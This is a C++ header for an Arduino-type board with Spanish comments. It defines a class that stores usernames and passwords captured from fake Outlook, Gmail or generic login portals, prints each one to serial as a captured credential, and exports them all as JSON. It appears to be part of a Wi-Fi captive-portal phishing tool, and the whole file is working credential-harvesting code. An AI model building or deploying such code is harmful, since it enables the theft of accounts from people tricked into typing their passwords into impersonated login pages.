#ifndef CREDENTIALS_H
#define CREDENTIALS_H

#include <Arduino.h>
#include "config.h"

struct Credential {
  String username;
  String password;
  String timestamp;
  String portalType;
};

class CredentialManager {
private:
  static Credential credentials[MAX_CREDENTIALS];
  static int credentialCount;
  
public:
  static void save(String username, String password, 
                   String clientIP = "", String userAgent = "") {
    
    if (credentialCount >= MAX_CREDENTIALS) {
      Serial.println("[WARNING] Max credentials reached");
      return;
    }
    
    credentials[credentialCount].username = username;
    credentials[credentialCount].password = password;
    credentials[credentialCount].timestamp = getTimestamp();
    credentials[credentialCount].portalType = getPortalTypeName();
    
    credentialCount++;
    
    // Mostrar en Serial
    Serial.println("\n=== CREDENCIAL CAPTURADA ===");
    Serial.println("Portal: " + getPortalTypeName());
    Serial.println("Usuario: " + username);
    Serial.println("Contraseña: " + password);
    Serial.println("Timestamp: " + credentials[credentialCount-1].timestamp);
    Serial.println("============================\n");
  }
  
  static int getCount() {
    return credentialCount;
  }
  
  static String getAllAsJSON() {
    String json = "[";
    for(int i = 0; i < credentialCount; i++) {
      json += "{";
      json += "\"id\":" + String(i+1) + ",";
      json += "\"username\":\"" + escapeJson(credentials[i].username) + "\",";
      json += "\"password\":\"" + escapeJson(credentials[i].password) + "\",";
      json += "\"timestamp\":\"" + credentials[i].timestamp + "\",";
      json += "\"portalType\":\"" + credentials[i].portalType + "\"";
      json += "}";
      if(i < credentialCount-1) json += ",";
    }
    json += "]";
    return json;
  }
  
  static void listAll() {
    Serial.println("\n=== TODAS LAS CREDENCIALES ===");
    for(int i = 0; i < credentialCount; i++) {
      Serial.print(i + 1);
      Serial.print(". [");
      Serial.print(credentials[i].portalType);
      Serial.print("] ");
      Serial.print(credentials[i].timestamp);
      Serial.print(" - ");
      Serial.print(credentials[i].username);
      Serial.print(":");
      Serial.println(credentials[i].password);
    }
    Serial.println("==============================\n");
  }
  
  static void clearAll() {
    credentialCount = 0;
    Serial.println("[INFO] Credenciales borradas");
  }
  
private:
  static String escapeJson(String input) {
    input.replace("\\", "\\\\");
    input.replace("\"", "\\\"");
    input.replace("\n", "\\n");
    input.replace("\r", "\\r");
    input.replace("\t", "\\t");
    return input;
  }
  
  static String getTimestamp() {
    unsigned long seconds = millis() / 1000;
    unsigned long minutes = seconds / 60;
    unsigned long hours = minutes / 60;
    
    seconds %= 60;
    minutes %= 60;
    
    char buffer[20];
    sprintf(buffer, "%02lu:%02lu:%02lu", hours, minutes, seconds);
    return String(buffer);
  }
  
  static String getPortalTypeName() {
    switch(CURRENT_PORTAL) {
      case OUTLOOK: return "Outlook";
      case GMAIL: return "Gmail";
      default: return "Generic";
    }
  }
};

Credential CredentialManager::credentials[MAX_CREDENTIALS];
int CredentialManager::credentialCount = 0;

#endif